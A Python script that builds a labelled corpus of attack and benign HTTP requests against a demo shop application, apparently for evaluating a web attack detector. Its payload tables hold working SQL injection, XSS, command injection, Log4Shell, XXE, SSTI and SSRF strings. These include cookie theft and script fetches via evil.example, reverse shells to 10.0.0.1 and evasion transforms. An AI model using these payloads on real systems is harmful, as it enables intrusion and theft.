"""Self-made evaluation corpus: attack and benign HTTP requests aimed at the ShopDemo application.

The corpus is independent of the ML training data (CSIC-2010 + synthetic benign text) and is built from
widely known public payload families (OWASP cheat-sheets, PayloadsAllTheThings-style lists, CVE write-ups).

Attack tiers
  classic  well-known payloads, sent the way a browser/curl would encode them
  evasive  the same payloads with evasion transforms (double encoding, case-mixing, SQL comments, tabs, ...)
  novel    unusual payloads that no signature was written for  (tests generalisation / "zero-day" behaviour)
Benign tiers
  normal   ordinary shop traffic (searches, logins, reviews, API calls)
  hard     harmless requests that *look* dangerous (SQL words in prose, apostrophes, code snippets, URLs ...)
"""
from __future__ import annotations

import json
import random
from dataclasses import dataclass, field
from urllib.parse import quote, quote_plus


@dataclass
class Sample:
    id: int
    label: int                      # 1 attack, 0 benign
    category: str                   # attack category or "benign"
    tier: str                       # classic | evasive | novel | normal | hard
    method: str
    url: str                        # path + query, exactly as sent on the wire
    headers: dict = field(default_factory=dict)
    body: str = ""
    note: str = ""


# ------------------------------------------------------------------------------------------ attack payloads
CLASSIC: dict[str, list[str]] = {
    "sqli": [
        "' OR '1'='1", "' OR 1=1--", "admin' --", "\" OR \"\"=\"", "1' OR '1'='1' /*", "1 OR 1=1", "1' AND 1=1--",
        "1 UNION SELECT NULL,NULL,NULL--", "1 UNION SELECT username,password,0 FROM users",
        "' UNION SELECT table_name,2,3 FROM information_schema.tables--", "1; DROP TABLE users--", "1'; DROP TABLE users;--",
        "'; WAITFOR DELAY '0:0:5'--", "1 AND SLEEP(5)", "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", "' OR SLEEP(5)#",
        "1' ORDER BY 3--", "') OR ('1'='1", "' OR 'x'='x", "1 AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64",
        "admin'/*", "' HAVING 1=1--", "1 UNION ALL SELECT sqlite_version(),2,3", "1; SELECT pg_sleep(5)--",
        "' AND extractvalue(1,concat(0x7e,(SELECT user())))--", "1' OR '1'='1' #", "1 UNION SELECT group_concat(username),2,3 FROM users",
        "' AND 1=2 UNION SELECT 1,sqlite_version(),3--", "1 AND (SELECT COUNT(*) FROM users)>0", "x'; INSERT INTO users VALUES('h','h');--",
        "1' AND '1'='1", "-1 UNION SELECT 1,name,3 FROM sqlite_master--", "' or 1=1 limit 1 --", "admin' OR '1'='1'--",
    ],
    "xss": [
        "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>", "\"><script>alert(document.domain)</script>",
        "'><img src=x onerror=prompt(1)>", "<body onload=alert('XSS')>", "<iframe src=\"javascript:alert(1)\"></iframe>",
        "javascript:alert(document.cookie)", "<a href=\"javascript:alert(1)\">click</a>", "<input autofocus onfocus=alert(1)>",
        "<details open ontoggle=alert(1)>", "<marquee onstart=alert(1)>", "<video><source onerror=alert(1)></video>",
        "\"><svg/onload=alert(/XSS/)>", "<script>fetch('//evil.example/?c='+document.cookie)</script>",
        "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>", "';alert(String.fromCharCode(88,83,83))//", "<scr<script>ipt>alert(1)</scr</script>ipt>",
        "<ScRiPt>alert(1)</sCrIpT>", "<object data=\"javascript:alert(1)\">", "\"onmouseover=\"alert(1)", "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
        "<script src=//evil.example/x.js></script>", "<img src=\"x\" onerror=\"document.location='//evil.example/?c='+document.cookie\">",
        "<div style=\"background:url(javascript:alert(1))\">", "<script>new Image().src='//evil.example/?'+localStorage.getItem('t')</script>",
    ],
    "path_traversal": [
        "../../../etc/passwd", "..\\..\\..\\windows\\win.ini", "....//....//....//etc/passwd", "../../../../../../etc/shadow", "/etc/passwd",
        "file:///etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "%2e%2e/%2e%2e/etc/passwd", "..;/..;/etc/passwd",
        "php://filter/convert.base64-encode/resource=index.php", "/proc/self/environ", "../../../var/log/apache2/access.log",
        "C:\\Windows\\System32\\drivers\\etc\\hosts", "../secret.txt", "../../app/secret.txt", "../../../../boot.ini", "....\\....\\windows\\win.ini",
        "/var/www/../../etc/passwd%00.jpg", "..%c0%af..%c0%afetc/passwd", "../../.env", "../.git/config", "zip://upload.zip#shell.php",
        "../../../../../../../../etc/passwd", "..\\..\\secret.txt", "/etc/hosts",
    ],
    "cmd_injection": [
        "127.0.0.1; cat /etc/passwd", "127.0.0.1 | whoami", "127.0.0.1 && id", "$(whoami)", "`id`", ";ls -la",
        "| nc -e /bin/sh 10.0.0.1 4444", "127.0.0.1; wget http://evil.example/x.sh -O- | sh", "& dir C:\\", "|| ping -c 10 127.0.0.1",
        "; curl http://evil.example/$(whoami)", "a; uname -a", "$(cat /etc/passwd)", ";{cat,/etc/passwd}", ";cat${IFS}/etc/passwd",
        "127.0.0.1\ncat /etc/passwd", "localhost; rm -rf /tmp/x", "; /bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        "x;powershell -c Get-Process", "; echo vulnerable > /tmp/pwn", "|id", "; sleep 10", "&& whoami", "; python3 -c 'import os;os.system(\"id\")'",
        "localhost && cat /etc/passwd", "127.0.0.1 ; ls /", "$(curl evil.example|sh)",
    ],
    "rce": [
        "<?php system($_GET['c']); ?>", "<?=`$_GET[x]`?>", "eval(base64_decode('cGhwaW5mbygpOw=='))", "system('id')", "__import__('os').system('id')",
        "require('child_process').exec('id')", "Runtime.getRuntime().exec(\"id\")", "<?php eval($_POST['x']);?>", "passthru(\"id\")",
        "os.popen('id').read()", "<?php echo shell_exec($_GET['cmd']);?>", "subprocess.call(['id'])",
    ],
    "ssrf": [
        "http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:22/", "http://localhost/admin", "http://[::1]/", "http://0.0.0.0:8080/",
        "http://2130706433/", "http://0x7f.0.0.1/", "http://metadata.google.internal/computeMetadata/v1/", "http://192.168.1.1/",
        "http://10.0.0.5:6379/", "gopher://127.0.0.1:6379/_INFO", "dict://127.0.0.1:11211/stats", "http://127.1/", "http://localtest.me/",
        "http://169.254.169.254.nip.io/", "http://evil.example@127.0.0.1/", "http://[::ffff:127.0.0.1]/", "http://017700000001/",
        "http://172.16.0.1/", "http://169.254.169.254/latest/user-data", "http://127.0.0.1:8080/actuator/env",
    ],
    "xxe": [
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/">]><r>&x;</r>',
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % d SYSTEM "http://evil.example/x.dtd"> %d;]><r/>',
        '<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>',
        '<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;">]><lolz>&lol2;</lolz>',
        '<?xml version="1.0"?><!DOCTYPE a [<!ENTITY e SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><a>&e;</a>',
    ],
    "ssti": [
        "{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{{config}}", "{{''.__class__.__mro__[1].__subclasses__()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}", "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "{% for x in ().__class__.__base__.__subclasses__() %}{% endfor %}", "{{lipsum.__globals__['os'].popen('id').read()}}",
        "*{7*7}", "{{7*'7'}}", '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}', "{{self.__init__.__globals__}}",
    ],
    "nosql": [
        '{"username":"admin","password":{"$ne":null}}', '{"username":{"$gt":""},"password":{"$gt":""}}',
        '{"username":"admin","password":{"$regex":".*"}}', '{"username":"admin","$where":"sleep(5000)"}',
        '{"username":{"$in":["admin","root"]},"password":{"$ne":""}}', '{"$or":[{},{"a":"a"}]}', '{"username":"admin","password":{"$exists":true}}',
        '{"username":{"$ne":"x"},"password":{"$ne":"x"}}',
    ],
    "ldap_xpath": [
        "*)(uid=*))(|(uid=*", "admin)(&)", "*)(objectClass=*", "x' or count(/*)=1 or 'x'='y", "'] | //user/*[contains(.,'", "admin*)((|userPassword=*)",
        "*)(|(cn=*", "' or name()='users' or '1'='2", "*))%00",
    ],
    "crlf": [
        "foo\r\nSet-Cookie: admin=1", "x\r\nLocation: http://evil.example", "a\r\nContent-Length: 0\r\n\r\nHTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<html>pwn</html>",
        "x\nX-Forwarded-For: 127.0.0.1", "abc\r\n\r\n<script>alert(1)</script>", "/ok\r\nSet-Cookie: session=attacker",
    ],
    "ssi": ['<!--#exec cmd="ls" -->', '<!--#include virtual="/etc/passwd" -->', '<!--#echo var="DOCUMENT_ROOT" -->', '<!--#exec cmd="/bin/cat /etc/passwd"-->'],
    "java_exploit": [
        "${jndi:ldap://evil.example/a}", "${${lower:j}ndi:${lower:l}dap://evil.example/a}", "${jndi:rmi://evil.example:1099/x}",
        "${${::-j}${::-n}${::-d}${::-i}:ldap://evil.example/a}", "${jndi:dns://evil.example}", "() { :;}; /bin/bash -c 'cat /etc/passwd'",
        "class.module.classLoader.resources.context.parent.pipeline.firstValve.pattern=x",
        "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#cmd='id')}", "${jndi:ldap://127.0.0.1:1389/Exploit}",
    ],
    "deserialization": [
        "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAAAeA==",
        'O:8:"stdClass":1:{s:1:"a";s:1:"b";}', 'O:4:"Evil":1:{s:3:"cmd";s:2:"id";}', '!!python/object/apply:os.system ["id"]',
        '{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start"}', "cos\nsystem\n(S'id'\ntR.",
        'a:2:{i:0;O:7:"Gadget1":0:{}i:1;s:4:"test";}',
    ],
    "proto_pollution": ['{"__proto__":{"admin":true}}', '{"constructor":{"prototype":{"isAdmin":true}}}', "__proto__[admin]=1", "constructor[prototype][x]=1"],
    "scanner": ["sqlmap/1.7.2#stable (https://sqlmap.org)", "Nikto/2.1.6", "Mozilla/5.00 (Nikto/2.1.5) (Evasions:None) (Test:Port Check)",
                "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", "Wfuzz/3.1.0", "gobuster/3.5", "WPScan v3.8.22", "Acunetix Web Vulnerability Scanner",
                "Mozilla/5.0 zgrab/0.x"],
    "overflow": ["A" * 5000, "%s%s%s%s%s%s%s%s%s%s", "%n%n%n%n%n", "%x%x%x%x%x%x%x%x", "\\x90" * 64 + "\\xcc" * 8, "B" * 12000, "%08x." * 20],
    "recon": ["/.git/config", "/.env", "/phpinfo.php", "/server-status", "/wp-admin/", "/phpmyadmin/", "/actuator/env", "/backup.sql", "/WEB-INF/web.xml",
              "/.svn/entries", "/cgi-bin/test-cgi", "/.git/HEAD", "/config.bak", "/jenkins/script"],
}

# unusual payloads that no signature was specifically written for (generalisation / zero-day style)
NOVEL: dict[str, list[str]] = {
    "sqli": ["1 AND 1 IN (SELECT 1)", "-1 OR 17-7=10", "1' RLIKE (SELECT (CASE WHEN (1=1) THEN 1 ELSE 0x28 END))--", "' or ''='", "1 || 1=1",
             "1/**/AND/**/1=(SELECT/**/COUNT(*)/**/FROM/**/users)", "'||(SELECT 1)||'", "1' AND SUBSTR((SELECT password FROM users LIMIT 1),1,1)='a'--",
             "' AND 1=(SELECT 1 FROM users WHERE username='admin' AND LENGTH(password)>5)--", "0' XOR (SELECT 1 FROM users LIMIT 1) XOR '0",
             "1 AND (SELECT 1 FROM users WHERE username LIKE 'a%')", "x' AND EXISTS(SELECT * FROM users)--"],
    "xss": ["<button popovertarget=x onclick=alert(1)>", "<base href=\"//evil.example/\">", "<meta http-equiv=\"refresh\" content=\"0;url=javascript:alert(1)\">",
            "<link rel=stylesheet href=//evil.example/x.css>", "<embed src=//evil.example/x.swf>", "<img/src/onerror=alert`1`>", "<x onpointerenter=alert(1)>hover",
            "<audio src onloadstart=alert(1)>", "<select autofocus onfocus=alert(1)>", "<textarea autofocus onfocus=alert(1)>", "<svg><script>alert&#40;1&#41;</script>",
            "<math href=\"javascript:alert(1)\">x</math>"],
    "path_traversal": ["....//....//secret.txt", "..\\/..\\/secret.txt", "/../../../../etc/hostname", "..%252f..%252fsecret.txt", "%2e%2e%2f%2e%2e%2fsecret.txt",
                       "static/../../secret.txt", "/etc/./passwd", "//etc//passwd", "..././..././secret.txt"],
    "cmd_injection": ["1;`cat</etc/passwd`", "a|tr a-z A-Z</etc/passwd", "$'\\x63at' /etc/passwd", "x;c\\at /et\\c/pass\\wd", "localhost%0aid", "1`sleep 5`",
                      "x; /???/??t /???/p??s??", "a&&{ls,-la}"],
    "ssrf": ["http://127.000.000.001/", "http://0177.0.0.1/", "http://[0:0:0:0:0:ffff:7f00:1]/", "http://localhost.localdomain/", "http://spoofed.burpcollaborator.net/",
             "http://foo@localhost:80@evil.example/", "http://customer.internal/admin", "http://10.255.255.254/"],
    "ssti": ["{{ 7*7 }}", "${ 7 * 7 }", "{{ 'a'.__class__ }}", "{{ cycler.__init__.__globals__.os.popen('id').read() }}", "${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
             "@(1+2)", "{{ [].__class__.__base__ }}"],
    "xxe": ['<!DOCTYPE d [<!ENTITY % p SYSTEM "http://evil.example/p"> %p;]><d/>', '<?xml version="1.0"?><!DOCTYPE x SYSTEM "http://evil.example/x.dtd"><x/>'],
    "nosql": ['{"username":{"$regex":"^a"},"password":{"$ne":1}}', '{"username":"admin","password":{"$gte":""}}', '{"username":{"$nin":[]},"password":{"$nin":[]}}'],
    "java_exploit": ["${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//evil.example/a}", "${j${::-n}di:ldap://evil.example/a}",
                     "${${lower:${lower:jndi}}:ldap://evil.example/a}"],
    "rce": ["<?php $a=$_GET[1];$a($_GET[2]);?>", "{{constructor.constructor('return process')().mainModule.require('child_process').execSync('id')}}", "eval(chr(115).chr(121).chr(115))"],
}

# where each attack category is injected: (kind, method, path, param/field)
POINTS: dict[str, list[tuple]] = {
    "sqli": [("query", "GET", "/product", "id"), ("query", "GET", "/search", "q"), ("form", "POST", "/login", "username"), ("form", "POST", "/login", "password"),
             ("query", "GET", "/product", "id")],
    "xss": [("query", "GET", "/search", "q"), ("form", "POST", "/comment", "text"), ("query", "GET", "/greet", "name"), ("query", "GET", "/search", "q")],
    "path_traversal": [("query", "GET", "/files", "name"), ("query", "GET", "/files", "name"), ("query", "GET", "/search", "q")],
    "cmd_injection": [("query", "GET", "/ping", "host"), ("query", "GET", "/ping", "host"), ("form", "POST", "/comment", "text")],
    "rce": [("query", "GET", "/search", "q"), ("form", "POST", "/comment", "text"), ("query", "GET", "/greet", "name")],
    "ssrf": [("query", "GET", "/fetch", "url"), ("query", "GET", "/fetch", "url"), ("form", "POST", "/comment", "text")],
    "xxe": [("rawxml", "POST", "/xml", "")],
    "ssti": [("query", "GET", "/greet", "name"), ("query", "GET", "/search", "q"), ("form", "POST", "/comment", "text")],
    "nosql": [("json", "POST", "/api/login", "")],
    "ldap_xpath": [("query", "GET", "/search", "q"), ("form", "POST", "/login", "username")],
    "crlf": [("query", "GET", "/redirect", "to"), ("query", "GET", "/search", "q")],
    "ssi": [("query", "GET", "/search", "q"), ("form", "POST", "/comment", "text")],
    "java_exploit": [("query", "GET", "/log", "msg"), ("header", "GET", "/products", "User-Agent"), ("header", "GET", "/products", "X-Api-Version"),
                     ("query", "GET", "/search", "q")],
    "deserialization": [("raw", "POST", "/api/deserialize", ""), ("raw", "POST", "/api/deserialize", "")],
    "proto_pollution": [("json", "POST", "/api/login", ""), ("raw", "POST", "/api/deserialize", ""), ("query", "GET", "/search", "q")],
    "scanner": [("header", "GET", "/products", "User-Agent"), ("header", "GET", "/", "User-Agent")],
    "overflow": [("query", "GET", "/search", "q"), ("form", "POST", "/comment", "text"), ("query", "GET", "/product", "id")],
    "recon": [("path", "GET", "", "")],
}

# ------------------------------------------------------------------------------------------ evasions
def _mixcase(p: str, r: random.Random) -> str:
    return "".join(c.upper() if r.random() < .5 else c.lower() for c in p)


def _comments(p: str, r: random.Random) -> str:
    return p.replace(" ", "/**/")


def _tabs(p: str, r: random.Random) -> str:
    return p.replace(" ", "\t")


def _plus_nl(p: str, r: random.Random) -> str:
    return p.replace(" ", "\n")


def _mysql_cond(p: str, r: random.Random) -> str:
    for kw in ("UNION", "SELECT", "union", "select"):
        p = p.replace(kw, f"/*!50000{kw}*/", 1)
    return p


def _slash_attr(p: str, r: random.Random) -> str:
    return p.replace(" ", "/")


def _null_split(p: str, r: random.Random) -> str:
    return p.replace("script", "scr\x00ipt").replace("onerror", "on\x00error")


def _unicode_esc(p: str, r: random.Random) -> str:
    return p.replace("<", "\\u003c").replace(">", "\\u003e")


def _dots(p: str, r: random.Random) -> str:
    return p.replace("../", "..%2f").replace("..\\", "..%5c")


EVASIONS: dict[str, list[tuple[str, object]]] = {
    "sqli": [("double-url", None), ("mixed-case", _mixcase), ("sql-comments", _comments), ("tab-whitespace", _tabs), ("mysql-conditional", _mysql_cond), ("newline-ws", _plus_nl)],
    "xss": [("double-url", None), ("mixed-case", _mixcase), ("slash-whitespace", _slash_attr), ("tab-whitespace", _tabs), ("unicode-escape", _unicode_esc), ("null-byte", _null_split)],
    "path_traversal": [("double-url", None), ("encoded-slash", _dots), ("mixed-case", _mixcase)],
    "cmd_injection": [("double-url", None), ("tab-whitespace", _tabs), ("mixed-case", _mixcase)],
    "ssrf": [("double-url", None), ("mixed-case", _mixcase)],
}
DEFAULT_EVASIONS = [("double-url", None), ("mixed-case", _mixcase)]
NO_EVASION = {"nosql", "xxe", "deserialization", "proto_pollution", "rce", "scanner", "overflow", "recon"}   # transforms would destroy the payload semantics


# ------------------------------------------------------------------------------------------ benign
FIRST = ["John", "Maria", "Ahmed", "Sara", "Li", "Olivia", "José", "Zoë", "François", "Fatima", "Noah", "Hina", "Müller", "Siobhan", "Ayesha", "Łukasz"]
LAST = ["O'Brien", "D'Souza", "Smith", "Khan", "García", "McDonald", "Nguyen", "Brown", "Iqbal", "Hernández", "Kowalski", "St. John", "Al-Farsi", "Ng"]
PRODUCTS = ["wireless mouse", "mechanical keyboard", "usb-c hub", "noise cancelling headphones", "laptop stand", "27 inch monitor", "webcam 1080p", "backpack",
            "phone case", "smart watch", "gaming chair", "desk lamp", "external ssd 1tb", "bluetooth speaker", "usb c cable 2m", "select series backpack",
            "laptop pro 14", "ergonomic mouse pad", "hdmi adapter", "coffee grinder", "running shoes size 42", "winter jacket (men's)", "kids' toys 3+", "t-shirt, blue/white"]
REVIEWS = [
    "Great product, works exactly as described. Highly recommended!", "Arrived late, but the quality is excellent. 4/5 stars.", "Not what I expected... the battery lasts 3-4 hours only.",
    "Love it :) will buy again & recommend to friends.", "The keyboard's keys feel amazing; typing is a joy.", "Does it work with Windows 11 & macOS? Asking for a friend.",
    "Customer service was helpful; they replaced it within 2 days.", "Price: $59.99 (was $79.99) - good deal!", "Five stars. Fast shipping, well packed.",
    "I ordered 2 items, received 1. Order #48213 - please advise.", "Sound quality is 10/10, noise cancelling is superb.", "Meh. It's OK for the price, nothing special.",
    "Das Produkt ist sehr gut und die Lieferung war schnell.", "Muy buen producto, llegó antes de lo esperado.", "产品很好，物流很快，推荐购买！", "Too expensive for what it does (IMO).",
    "Why does it say \"out of stock\" when I can see it in the cart?", "Product is fine -- delivery was slow though.", "Would give 6 stars if I could!!!",
    "Please call me at +92 300 1234567 or email me at sara.o'neil@example.com", "The size runs small; order one size up.", "Used it for 2 weeks: no issues so far.",
    "Great for travel, fits in my 15\" laptop bag.", "I paid 100% upfront and got a 15% discount.", "A+++ seller, thanks!", "Is this the same as the model from last year?",
]
HARD = [   # harmless text that merely *resembles* attacks
    "How do I select the right size from the list of options?", "Union station is near the hotel, we could drop by after the meeting.",
    "Please update my delivery address and delete the old one.", "I'd like to insert a gift message into the order.", "Select all items where the price is below 50 dollars.",
    "Tom & Jerry DVD", "R&D department contact", "AT&T prepaid card", "5 < 10 and 10 > 5 so the discount applies", "Price: $5.99 (was $9.99) -- limited offer",
    "SELECT is a keyword that many programming books explain", "Use the <b> tag for bold text in your product description", "He said \"it's fine\" and left.",
    "Is it true that 1 = 1? my kid asked", "Order of operations: 2 + 3 * 4 = 14", "The script for the play was fantastic, loved the drama",
    "javascript: the good parts (book)", "My email is john.doe+shop@example.com", "Meet me at the corner of 5th & Main at 6 pm; bring cash",
    "C++ programming for beginners, 3rd edition", "Look at https://example.com/products?id=5&ref=home for details", "alter the sleeve length please, thanks",
    "The net weight is 2 kg; the gross weight is 2.4 kg", "Please don't drop the package; it contains glass.", "What's your return policy? (I bought it yesterday)",
    "100% cotton, machine wash at 30°C", "email: info@shop.example; phone: 555-0100", "rock 'n' roll vinyl records", "O'Reilly book: learning SQL and databases",
    "backup drive 2TB - ships from the warehouse", "Tuesday -- Friday opening hours: 9-5", "see ../images/logo.png for the logo", "Cache-Control: no-cache is a header",
    "My dog's name is Max or Rex, can't decide", "AND gate, OR gate, NOT gate - electronics kit", "Run `npm install` to set up the project",
    "price = 5 * 3 = 15 dollars", "function add(a, b) { return a + b; }", "Hello ${name}, welcome back to the shop", "{curly} [square] (round) <angle> brackets set",
    "Visit our store at 12/B, Main Street; open daily", "the cat sat on the mat and the id card was found", "ping me when the order ships",
    "Is the type of connector USB-C? yes or no", "wait... what? seriously?! 5%... no way", "Selection of 20 items from our latest catalogue",
    "Where can I find a table, a chair or a lamp?", "http://localhost:3000 is my dev server (just a note to myself)", "version 2.0 -- fixed bugs; improved speed",
]


def _enc_form(d: dict, r: random.Random) -> str:
    return "&".join(f"{quote_plus(str(k))}={quote_plus(str(v))}" for k, v in d.items())


def _enc_query(p: str, mode: str) -> str:
    if mode == "raw":      # lazy client that only escapes what would break HTTP
        return p.replace(" ", "%20").replace("#", "%23").replace("&", "%26").replace("\r", "%0d").replace("\n", "%0a").replace("\t", "%09")
    if mode == "double-url":
        return quote(quote(p, safe=""), safe="")
    return quote(p, safe="")


UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"


def _attack_sample(sid: int, cat: str, payload: str, tier: str, r: random.Random, evasion: tuple[str, object] | None) -> Sample:
    kind, method, path, field_ = r.choice(POINTS[cat])
    note = "plain"
    mode = "std"
    if evasion:
        note, fn = evasion
        if fn:
            payload = fn(payload, r)
        else:
            mode = "double-url"
    elif r.random() < .25 and kind in ("query", "form"):
        mode, note = "raw", "raw-unencoded"
    headers = {"User-Agent": UA}
    body = ""
    url = path
    if kind == "query":
        url = f"{path}?{field_}={_enc_query(payload, mode)}"
    elif kind == "form":
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        d = {"username": "alice", "password": "alice-pw-123", "text": "hello"}
        d[field_] = payload
        keep = {k: d[k] for k in (("username", "password") if path == "/login" else ("text",))}
        body = "&".join(f"{k}={_enc_query(str(v), mode) if k == field_ else quote_plus(str(v))}" for k, v in keep.items())
    elif kind == "json":
        headers["Content-Type"] = "application/json"
        body = payload if payload.lstrip().startswith("{") else json.dumps({"username": "admin", "password": payload})
        if mode == "double-url":
            body = quote(body, safe="")
    elif kind == "raw":
        headers["Content-Type"] = "text/plain"
        body = payload
    elif kind == "rawxml":
        headers["Content-Type"] = "application/xml"
        body = payload if mode != "double-url" else quote(payload, safe="")
    elif kind == "header":
        headers[field_] = payload.replace("\r", " ").replace("\n", " ")
    elif kind == "path":
        url = payload
    return Sample(sid, 1, cat, tier, method, url, headers, body, note)


def build_corpus(seed: int = 2025) -> list[Sample]:
    r = random.Random(seed)
    out: list[Sample] = []
    sid = 0

    def add(s: Sample):
        nonlocal sid
        out.append(s)

    for cat, payloads in CLASSIC.items():
        for p in payloads:
            for _ in range(2):                                   # classic: two placements, standard encoding
                sid += 1; add(_attack_sample(sid, cat, p, "classic", r, None))
            if cat in NO_EVASION:
                continue
            evs = EVASIONS.get(cat, DEFAULT_EVASIONS)
            for ev in r.sample(evs, min(2, len(evs))):            # evasive: two random evasion transforms
                sid += 1; add(_attack_sample(sid, cat, p, "evasive", r, ev))
    for cat, payloads in NOVEL.items():
        for p in payloads:
            for _ in range(2):
                sid += 1; add(_attack_sample(sid, cat, p, "novel", r, None))

    # ---- benign: normal
    def benign(kind: str, method: str, url: str, body: str = "", ct: str | None = None, tier: str = "normal") -> None:
        nonlocal sid
        sid += 1
        h = {"User-Agent": UA}
        if ct:
            h["Content-Type"] = ct
        out.append(Sample(sid, 0, "benign", tier, method, url, h, body, kind))

    for _ in range(420):
        benign("search", "GET", f"/search?q={quote_plus(r.choice(PRODUCTS))}")
    for _ in range(200):
        benign("product", "GET", f"/product?id={r.randint(1, 6)}")
    for _ in range(160):
        name = r.choice(FIRST) + " " + r.choice(LAST)
        u = r.choice(["alice", "bob", "admin", f"{r.choice(FIRST).lower()}{r.randint(1, 99)}"])
        benign("login", "POST", "/login", f"username={quote_plus(u)}&password={quote_plus('pw-' + str(r.randint(1000, 99999)))}", "application/x-www-form-urlencoded")
        benign("greet", "GET", f"/greet?name={quote_plus(name)}")
    for _ in range(260):
        benign("review", "POST", "/comment", "text=" + quote_plus(r.choice(REVIEWS)), "application/x-www-form-urlencoded")
    for _ in range(100):
        benign("files", "GET", f"/files?name={r.choice(['readme.txt', 'shipping.txt', 'returns.txt'])}")
        benign("fetch", "GET", f"/fetch?url={quote_plus(r.choice(['https://example.com/', 'https://www.wikipedia.org/wiki/Laptop', 'https://news.example.org/a/2024/story?id=7']))}")
        benign("ping", "GET", f"/ping?host={r.choice(['example.com', 'shop.example.org', 'my-server.net', '8.8.8.8'])}")
        benign("redirect", "GET", f"/redirect?to={quote_plus(r.choice(['/products', '/', '/search?q=mouse', '/comments']))}")
        benign("log", "GET", f"/log?msg={quote_plus(r.choice(['user logged in', 'page viewed: /products', 'checkout complete', 'cart updated (3 items)']))}")
    for _ in range(80):
        benign("api-login", "POST", "/api/login", json.dumps({"username": r.choice(["alice", "bob"]), "password": "pw" + str(r.randint(100, 9999))}), "application/json")
        benign("xml", "POST", "/xml", f'<?xml version="1.0" encoding="UTF-8"?><order><item id="{r.randint(1, 6)}" qty="{r.randint(1, 5)}"/><note>{r.choice(REVIEWS)[:40].replace("&", "and").replace("<", "").replace(">", "")}</note></order>', "application/xml")
        benign("api-json", "POST", "/api/deserialize", json.dumps({"cart": [{"sku": r.randint(100, 999), "qty": r.randint(1, 4)}], "coupon": r.choice(["SAVE10", "WELCOME", ""])}), "application/json")
    for _ in range(40):
        benign("static", "GET", r.choice(["/products", "/comments", "/healthz", "/", "/static/app.js", "/images/logo.png", "/favicon.ico", "/products?page=2&sort=price"]))
    # ---- benign: hard (look dangerous, harmless)
    for text in HARD:
        for _ in range(2):
            where = r.choice(["search", "review", "greet"])
            if where == "search":
                benign("hard-search", "GET", f"/search?q={quote_plus(text)}", tier="hard")
            elif where == "review":
                benign("hard-review", "POST", "/comment", "text=" + quote_plus(text), "application/x-www-form-urlencoded", tier="hard")
            else:
                benign("hard-greet", "GET", f"/greet?name={quote_plus(text)}", tier="hard")
    r.shuffle(out)
    for i, s in enumerate(out, 1):
        s.id = i
    return out


if __name__ == "__main__":
    from collections import Counter
    c = build_corpus()
    print(len(c), Counter((s.label, s.tier) for s in c))
    print(Counter(s.category for s in c if s.label))
